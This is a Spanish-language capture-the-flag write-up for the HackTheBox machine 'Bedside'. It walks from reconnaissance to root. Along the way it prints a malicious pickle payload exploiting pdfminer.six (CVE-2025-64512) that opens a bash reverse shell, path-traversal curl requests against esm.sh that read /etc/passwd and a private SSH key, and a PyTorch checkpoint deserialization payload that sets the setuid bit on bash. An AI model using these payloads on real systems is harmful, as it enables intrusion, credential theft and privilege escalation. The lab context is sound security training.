# Bedside - HackTheBox

## Reconocimiento

Vamos a realizar un escaneo de puertos con nmap para ver que servicios están corriendo en la máquina.

```bash
sudo nmap -p- --open -sS --min-rate 5000 -Pn -vvv -n 10.129.248.191 -oG allPorts

PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 63
80/tcp open  http    syn-ack ttl 63
```

Veamos las versiones de los servicios que están corriendo en la máquina.

```bash
sudo nmap -sCV -p22,80 10.129.248.191

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68
|_http-server-header: Apache/2.4.68 (Debian)
|_http-title: Did not follow redirect to http://bedside.htb/
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Editamos el /etc/hosts para añadir la IP de la máquina y el dominio bedside.htb.

Entramos al dominio y vemos un página de una clínica:

![alt text](image.png)

Veamos que tecnologías están corriendo en la página con whatweb.

```bash
whatweb "http://bedside.htb/"
http://bedside.htb/ [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], Email[contact@bedside.htb], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Clinic - bedside.htb]
```

Vemos un servidor apache corriendo en la máquina y un correo electrónico de contacto.

Vamos a ver si hay algún directorio oculto con gobuster.

```bash
gobuster dir -u http://bedside.htb/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 200 -x txt,js,html,bak

javascript           (Status: 301) [Size: 355] [--> http://bedside.htb/javascript/]
```

No hay gran cosa, solo un directorio llamado javascript forbidden.

Vamos a ver si hay algún subdominio con gobuster.

```bash
gobuster dns -domain bedside.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 200
```

No sale gran cosa, usamos la herramienta sublist3r para ver si encontramos algún subdominio.

```bash
python3 sublist3r.py -d bedside.htb
```

Nos bloquea.

Usamos gobuster con la opción de vhost para ver si encontramos algún subdominio.

```bash
gobuster vhost -u http://bedside.htb/ -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 200
```

Usamos wfuzz para ver si encontramos algún subdominio.

```bash
wfuzz -c --hc=403,301 -t 20 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.bedside.htb" http://bedside.htb

000000600:   200        79 L     331 W      3152 Ch     "research"
```

Vamos otra vez a /etc/hosts y añadimos el subdominio research.bedside.htb con la IP de la máquina.

Vemos un panel de subida de archivos:

![alt text](image-1.png)

Vemos con whatweb que tecnologías están corriendo en el subdominio.

```bash
http://research.bedside.htb/ [200 OK] Apache[2.4.68], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.68 (Debian)], IP[10.129.248.191], Title[Bedside Research Portal - research.bedside.htb], X-Powered-By[pdfminer.six]
```

Vemos que usa pdfminer.six, una librería de Python para trabajar con archivos PDF.

## Explotación de la vulnerabilidad CVE-2025-64512

https://github.com/saadhassan77/CVE-2025-64512---pdfminer.six-Remote-Code-Execution-RCE-
https://www.cvedetails.com/cve/CVE-2025-64512/
https://github.com/advisories/GHSA-wf5f-4jwr-ppcp

Vemos una vulnerabilidad en la librería pdfminer.six que nos permite ejecutar código remoto, vamos a probar si nos permite subir un archivo PDF con código malicioso para ejecutar código remoto en la máquina.

```
Pdfminer.six is a community maintained fork of the original PDFMiner, a tool for extracting information from PDF documents. Prior to version 20251107, pdfminer.six will execute arbitrary code from a malicious pickle file if provided with a malicious PDF file. The `CMapDB._load_data()` function in pdfminer.six uses `pickle.loads()` to deserialize pickle files. These pickle files are supposed to be part of the pdfminer.six distribution stored in the `cmap/` directory, but a malicious PDF can specify an alternative directory and filename as long as the filename ends in `.pickle.gz`. A malicious, zipped pickle file can then contain code which will automatically execute when the PDF is processed. Version 20251107 fixes the issue.
```

Vemos que la vulnerabilidad está en nombrar el archivo con la extensión .pickle.gz y que contenga código malicioso, vamos a crear un archivo PDF con código malicioso para subirlo al servidor.

```python
import pickle
import os
import gzip

class Exploit:
    def __reduce__(self):
        code = "__import__('os').system('bash -c \"bash -i >& /dev/tcp/<IP>/4444 0>&1\"')"
        return (eval, (code,))
with gzip.open('evil.pickle.gz', 'wb') as f:
    pickle.dump(Exploit(), f)
```



```bash
python3 exploit.py
```

Este es un PDF malicioso, lo haremos con CMap, que es un archivo de mapa de caracteres que pdfminer.six usa para procesar archivos PDF. Vamos a crear un archivo CMap malicioso que ejecute código remoto.

```
pdf = """%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj

2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj

3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj

4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj

5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2Fmalicious
/DescendantFonts [6 0 R]
>>
endobj

6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj

7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj

xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF"""

with open("malicious.pdf", "w") as f:
    f.write(pdf_content)
```

Vemos que el PDF malicioso se llama malicious.pdf

Ahora vamos a subir el archivo malicious.pdf y evil.pickle.gz al servidor y ver si nos permite ejecutar código remoto.

```bash
sudo nc -lvnp 4444
```

```bash
datawrangler@data-wrangler:/var/www/research.bedside.htb$id   
uid=988(datawrangler) gid=1001(dataops) groups=1001(dataops)
```

Estamos como el usuario datawrangler.

## Escalada de privilegios

Vamos a realizar un tratamiento de la TTY:

```bash
script /dev/null -c /bin/bash
CTRL+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 40 cols 120
```

```bash
sudo -l
bash: sudo: command not found

crontab -l
bash: crontab: command not found

getcaps -l 2>/dev/null

find / -perm -4000 2>/dev/null # Nada relevante
```

Busquemos archivos con permisos de escritura para el usuario datawrangler:

```bash
find / -user datawrangler -perm -u=w 2>/dev/null
```

Vemos un archivo llamado portscann.sh en el directorio /tmp.

Vemos que le pertenece tambien el directorio /datastore y que tiene permisos de escritura para el usuario datawrangler.

```bash
datawrangler@data-wrangler:/datastore$ ls
checkpoints  logs  models  processed  raw  staging
```

No hay nada relevante, ejecutamos el archivo portscann.sh a la red interna:

```bash
./portscan.sh 172.17.0.1

22
80
3000
```

El código del archivo portscan.sh es el siguiente:

```bash
#!/usr/bin/env bash
# scan-1-5000.sh
# Basic port scanner for ports 1..5000 using /dev/tcp and timeout
# Usage: ./scan-1-5000.sh 10.0.0.5
# Note: Requires `timeout` (coreutils). No root required for TCP connect checks.

set -euo pipefail

if [ $# -lt 1 ]; then
  echo "Usage: $0 <IP-or-hostname> [concurrency]"
  exit 2
fi

TARGET="$1"
CONCURRENCY="${2:-200}"   # default parallel jobs
TIMEOUT_SECS=1           # seconds to wait for a connection attempt

# sanity checks
if ! command -v timeout >/dev/null 2>&1; then
  echo "This script requires 'timeout' (coreutils). Install it or use a system with it." >&2
  exit 3
fi

# worker: test a single port
scan_port() {
  local ip="$1"
  local port="$2"

  # Try to open TCP connection using bash /dev/tcp in a timeout wrapper.
  # Redirect stdout/stderr away; we only care about success (exit code 0).
  if timeout "${TIMEOUT_SECS}" bash -c ">/dev/tcp/${ip}/${port}" >/dev/null 2>&1; then
    printf "%s\n" "${port}"
  fi
}

export -f scan_port

# Use a simple job queue with backgrounded workers limited by CONCURRENCY.
# This is intentionally simple and POSIX-friendly.
open_ports=()
pids=()
jobcount=0

for port in $(seq 1 5000); do
  # launch scan in background
  scan_port "$TARGET" "$port" &
  pids+=($!)
  jobcount=$((jobcount+1))

  # if we've reached concurrency limit, wait for any job to finish
  if [ "$jobcount" -ge "$CONCURRENCY" ]; then
    # wait for the first background job to finish to free a slot
    wait -n 2>/dev/null || wait "${pids[0]}" 2>/dev/null || true

    # prune finished PIDs from array (keep it small)
    newpids=()
    for pid in "${pids[@]}"; do
      if kill -0 "$pid" 2>/dev/null; then
        newpids+=("$pid")
      fi
    done
    pids=("${newpids[@]}")
    jobcount="${#pids[@]}"
  fi
done

# wait for remaining jobs
wait

# Because workers print only the port number, collect and sort them for output.
# We re-run the scan but redirect results to a temporary file in the loop above would be cleaner;
# to keep the script short, re-run a lightweight check to gather open ports:
tmpfile=$(mktemp)
trap 'rm -f "$tmpfile"' EXIT

for port in $(seq 1 5000); do
  if timeout "${TIMEOUT_SECS}" bash -c ">/dev/tcp/${TARGET}/${port}" >/dev/null 2>&1; then
    echo "$port" >> "$tmpfile"
  fi
done

if [ ! -s "$tmpfile" ]; then
  echo "No open ports found in range 1-5000 on ${TARGET} (within ${TIMEOUT_SECS}s per port)."
  exit 0
fi
```

Vemos que el script hace un escaneo de puertos del 1 al 5000 y nos devuelve los puertos abiertos 22, 80 y 3000.

Además, vemos que el script usa /dev/tcp para hacer el escaneo de puertos, lo que nos indica que podemos usar /dev/tcp para conectarnos a los puertos abiertos.

```bash
nc -nv 172.17.0.1 3000
```

No tenemos nc, netcat, pero podemos usar bash para conectarnos al puerto 3000:

```bash
exec 3<>/dev/tcp/172.17.0.1/3000
printf 'GET / HTTP/1.0\r\nHost: 172.17.0.1\r\n\r\n' >&3
cat <&3
exec 3>&-
```

Vemos que hace uso de esm.sh, un servicio que permite importar módulos de npm en el navegador.

Este servicio nos permite importar módulos de npm en el navegador, lo que nos permite ejecutar código JavaScript en el navegador.

Buscando en Google vemos que esm.sh tiene un Local File Inclusion (LFI) que nos permite leer archivos locales en el servidor. 

https://github.com/advisories/GHSA-49pv-gwxp-532r

Vemos que la vulnerabilidad está en un path traversal que nos permite leer archivos locales en el servidor:

```
read /etc/passwd
# read /etc/passwd
curl --path-as-is 'http://localhost:9999/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'

# or read the database esm.db file
curl --path-as-is 'http://localhost:9999/pr/x/y@99/../../../../../../../esm.db?raw=1&module=1'
```

Vemos el archivo /etc/passwd y vemos un usuario developer 

```bash
curl --path-as-is 'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../etc/passwd?raw=1&module=1'
```

```
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
```

Vamos a ver si podemos leer el archivo /home/developer/.ssh/id_rsa para conectarnos al usuario developer.

```bash
curl --path-as-is 'http://172.17.0.1:3000/pr/x/y@99/../../../../../../../../../../home/developer/.ssh/id_rsa?raw=1&module=1'

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```

Como en la maquina intermedia no tenemos el comando ssh, vamos a copiar la clave privada a nuestra máquina local y conectarnos al usuario developer.

```python
python3 - <<'EOF' &
import socket, threading
TGT=('172.17.0.1',22); LPORT=8022
def pipe(a,b):
    try:
        while (d:=a.recv(4096)): b.sendall(d)
    except: pass
    finally:
        for s in (a,b):
            try: s.shutdown(socket.SHUT_RDWR)
            except: pass
def handle(c):
    s=socket.create_connection(TGT)
    threading.Thread(target=pipe,args=(c,s),daemon=True).start()
    pipe(s,c)
l=socket.socket(); l.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
l.bind(('0.0.0.0',LPORT)); l.listen(16)
while True:
    c,_=l.accept(); threading.Thread(target=handle,args=(c,),daemon=True).start()
EOF
```

Esto nos permite conectarnos al puerto 22 del usuario developer a través del puerto 8022 de nuestra máquina local.

```bash
ssh -i id_rsa -p 8022 developer@10.129.248.191 -vvv

developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)

developer@bedside:~$ sudo -l
User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

Veamos el código del archivo /opt/trainer/bedside_trainer.py para ver si podemos escalar privilegios a root.

```python
#!/usr/bin/env python3
"""
Bedside Clinic - MONAI trainer (v0.1.0-beta)

This software is an internal beta release intended for use by company staff and developers
for testing, experimentation, and development purposes only.

Key points:

- Staff must **exercise caution** and ensure proper backups of any data used with this tool.
- This tool should **not be used for clinical decision-making** or in patient care.
- Further development, testing, and validation are required before any production deployment.

Usage:
    python bedside_trainer.py [--epochs N] [--batch-size N] [--lr LR] [--scanner /dev/usbscanner0]

Notes:
- Root access is required if specifying a hardware scanner.
- RAW_DIR is currently a placeholder for future integration. Preprocessing features will be added in the future to handle more complex files (DICOM, NIfTI, etc.)
- Current data flow is as follows: [staging/] > [processed/] > (DataLoader) > model
- Script is currently fully functional with image files (jpeg, png, etc.). Refer to allowed extensions for supported types. 

"""

import os
import sys
import shutil
import argparse
from pathlib import Path
from datetime import datetime
import logging
import warnings
import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.tensorboard import SummaryWriter
from torch.utils.data import DataLoader

# MONAI imports
warnings.filterwarnings("ignore", category=FutureWarning)
from monai.data import Dataset, CacheDataset
from monai.transforms import (
    Compose, LoadImaged, EnsureChannelFirstd, ScaleIntensityd,
    RandSpatialCropd, ToTensord, EnsureTyped, ResizeWithPadOrCropd
)
from monai.handlers import CheckpointLoader  # <-- Correct import

# --------------------------
# Datastore paths
# --------------------------
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"

for d in (CHECKPOINT_DIR, LOGS_DIR, MODELS_DIR, PROCESSED_DIR, RAW_DIR, STAGING_DIR):
    d.mkdir(parents=True, exist_ok=True)

# --------------------------
# Logging setup
# --------------------------
log_file = LOGS_DIR / f"training_{datetime.now().strftime('%Y%m%d-%H%M%S')}.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

# --------------------------
# File types
# --------------------------
ALLOWED_EXTS = {
    "jpeg", "jpg", "png", "bmp", "tiff", "tif",
    "gif", "dcm", "ima", "mhd", "raw", "nrrd",
    "nii", "gz", "hdr", "img", "zip", "tar", "tar.gz", "7z",
    "pdf", "txt", "npy"
}

# --------------------------
# Device
# --------------------------
DEVICE = torch.device("cuda" if torch.cuda.is_available() else "cpu")

# --------------------------
# Utility functions
# --------------------------
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None

def is_nifti(p: Path):
    return p.suffix in (".nii", ".gz") and (p.name.endswith(".nii") or p.name.endswith(".nii.gz"))

def collect_processed_files(processed_dir: Path, limit=None):
    files = [p for p in processed_dir.glob("**/*") if p.is_file() and p.suffix.lower().lstrip(".") in ALLOWED_EXTS]
    if limit:
        files = files[:limit]
    return [{"image": str(p)} for p in files]

def conservative_promote_from_staging(staging_dir: Path, processed_dir: Path, max_files=100):
    promoted = 0
    for p in sorted(staging_dir.iterdir()):
        if promoted >= max_files:
            break
        if not p.is_file():
            continue
        ext = p.suffix.lower().lstrip(".")
        if ext in ALLOWED_EXTS:
            dest = processed_dir / p.name
            try:
                shutil.move(str(p), str(dest))
                promoted += 1
            except Exception as e:
                logger.warning(f"Failed to promote {p}: {e}")
    return promoted

def prepare_dataloader_from_processed(processed_dir: Path, batch_size: int):
    data = collect_processed_files(processed_dir)
    if not data:
        return None, 0

    contains_nifti = any(is_nifti(Path(d["image"])) for d in data)

    if contains_nifti:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            RandSpatialCropd(keys=["image"], roi_size=(64,64,64), random_size=False),
            EnsureTyped(keys=["image"])
        ])
        dataset = CacheDataset(data=data, transform=transforms, cache_rate=1.0, num_workers=1)
    else:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            ResizeWithPadOrCropd(keys=["image"], spatial_size=(64,64)),
            ToTensord(keys=["image"]),
            EnsureTyped(keys=["image"])
        ])
        dataset = Dataset(data=data, transform=transforms)

    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, num_workers=1)
    return dataloader, len(data)

def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="MONAI trainer with datastore integration")
    parser.add_argument("--epochs", "-e", type=int, default=50, help="Number of training epochs")
    parser.add_argument("--batch-size", "-b", type=int, default=4, help="Batch size")
    parser.add_argument("--lr", type=float, default=1e-3, help="Learning rate")
    parser.add_argument("--scanner", type=str, default=None, help="Hardware scanner device (requires root)")
    args = parser.parse_args()

    if args.scanner and os.geteuid() != 0:
        logger.error("Root access required to use a hardware scanner. Exiting.")
        sys.exit(1)

    NUM_EPOCHS = args.epochs
    BATCH_SIZE = args.batch_size
    LEARNING_RATE = args.lr
    SAVE_INTERVAL = 5

    logger.info(f"Device: {DEVICE}")

    dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
    if n_data == 0:
        promoted = conservative_promote_from_staging(STAGING_DIR, PROCESSED_DIR, max_files=200)
        if promoted:
            logger.info(f"Promoted {promoted} files from staging -> processed")
            dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
        else:
            logger.warning("No data available to train. Exiting.")
            return

    logger.info(f"Using {n_data} samples for training.")

    model = build_model(dataloader).to(DEVICE)
    optimizer = optim.Adam(model.parameters(), lr=LEARNING_RATE)
    loss_fn = nn.MSELoss()

    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

        # Minimal mock engine for MONAI handler compatibility
        class MockEngine:
            def __init__(self):
                self.state = type("State", (), {})()
                self.state.max_epochs = None
                self.state.epoch = 0

        engine = MockEngine()
        loader(engine)  # invoke the handler directly

        # Retrieve saved epoch if available
        if hasattr(engine.state, "epoch") and engine.state.epoch:
            start_epoch = engine.state.epoch
        elif hasattr(loader, "loaded_objects") and "epoch" in loader.loaded_objects:
            start_epoch = loader.loaded_objects["epoch"]

        logger.info(f"Resuming from epoch {start_epoch}")

    writer = SummaryWriter(log_dir=str(LOGS_DIR / datetime.now().strftime("%Y%m%d-%H%M%S")))

    # Training loop
    for epoch in range(start_epoch, NUM_EPOCHS):
        model.train()
        epoch_loss = 0.0
        for batch in dataloader:
            imgs = batch["image"].to(DEVICE)
            target = torch.zeros((imgs.shape[0], 1), device=DEVICE)

            optimizer.zero_grad()
            out = model(imgs)
            loss = loss_fn(out, target)
            loss.backward()
            optimizer.step()
            epoch_loss += float(loss.item())

        avg_loss = epoch_loss / max(1, len(dataloader))
        logger.info(f"[EPOCH {epoch+1}/{NUM_EPOCHS}] avg_loss: {avg_loss:.6f}")

        if (epoch + 1) % SAVE_INTERVAL == 0 or (epoch + 1) == NUM_EPOCHS:
            ckpt_payload = {
                "epoch": epoch + 1,
                "model": model.state_dict(),
                "optimizer": optimizer.state_dict()
            }
            ckpt_name = CHECKPOINT_DIR / f"checkpoint_epoch_{epoch+1}.pt"
            torch.save(ckpt_payload, ckpt_name)
            logger.info(f"Saved checkpoint: {ckpt_name}")

    # Save final model
    final_model_file = MODELS_DIR / f"final_model_{datetime.now().strftime('%Y%m%d-%H%M%S')}.pt"
    torch.save({"model": model.state_dict()}, final_model_file)
    logger.info(f"Saved final model: {final_model_file}")
    logger.info("Training completed.")
    writer.close()


if __name__ == "__main__":
    main()
```

Vemos que el script bedside_trainer.py se ejecuta con permisos de root, además, vemos que el script tiene un argumento --scanner que requiere permisos de root para ejecutarse.

find_latest_checkpoint() consulta el directorio /datastore/checkpoints y coge el .pt más reciente, luego lo carga con CheckpointLoader y ahí hace torch.load() que es vulnerable a la ejecución remota de código si el archivo .pt es malicioso.

Creamos un archivo .pt malicioso que ejecute código remoto para escalar privilegios a root.

CVE-2025-58756: https://github.com/advisories/GHSA-6vm5-6jv9-rjpj

Vamos a realizar un ataque de deserialización

```python
import os, torch
class P:
    def __reduce__(self):
        return (os.system, ('chmod u+s /bin/bash',))
torch.save({'model': P()}, '/datastore/checkpoints/a.pt')
```

Esto lo debemos poner en el directorio /datastore/checkpoints como usuario datawrangler pues developer no tiene permisos.

Ahora ejecutamos el script bedside_trainer.py con permisos de root y nos ejecutará el código malicioso que hemos puesto en el archivo malicious.pt.

Le vamos a dar permisos de escritura al directorio /datastore/checkpoints para el usuario developer.

```bash
chmod 777 /datastore
chmod 777 /datastore/*
```

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

```python
developer@bedside:/tmp$ sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
2026-12-18 21:32:48,787 | INFO | Device: cpu
2026-12-18 21:32:48,793 | INFO | Using 200 samples for training.
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 202, in main
    model = build_model(dataloader).to(DEVICE)
            ~~~~~~~~~~~^^^^^^^^^^^^
  File "/opt/trainer/bedside_trainer.py", line 157, in build_model
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
                   ~~~~^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 701, in __next__
    data = self._next_data()
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 1465, in _next_data
    return self._process_data(data)
           ~~~~~~~~~~~~~~~~~~^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/utils/data/dataloader.py", line 1491, in _process_data
    data.reraise()
    ~~~~~~~~~~~~^^
  File "/usr/local/lib/python3.13/dist-packages/torch/_utils.py", line 715, in reraise
    raise exception
```

Vemos que nos da un error, debemos eliminar todo lo de /datastore/processed y crear un .npy

```bash
/usr/bin/python3 -c "import numpy as np; np.save('/datastore/processed/a.npy', np.random.rand(64,64).astype('float32'))"
```

Ejecuitamos de nuevo el script bedside_trainer.py con permisos de root y nos ejecutará el código malicioso.

```bash
/bin/bash -p

bash-5.2# id
uid=1000(developer) gid=1000(developer) euid=0(root) groups=1000(developer),100(users)

bash-5.2# whoami
root
```

Logramos capturar la bandera de root y damos por finalizado el reto.

## Conclusión

Hemos logrado explotar la vulnerabilidad CVE-2025-64512 en pdfminer.six para obtener acceso inicial como el usuario datawrangler. Posteriormente, utilizando la vulnerabilidad de deserialización en el script bedside_trainer.py, hemos escalado privilegios a root. Este reto nos ha permitido practicar técnicas de reconocimiento, explotación de vulnerabilidades y escalada de privilegios.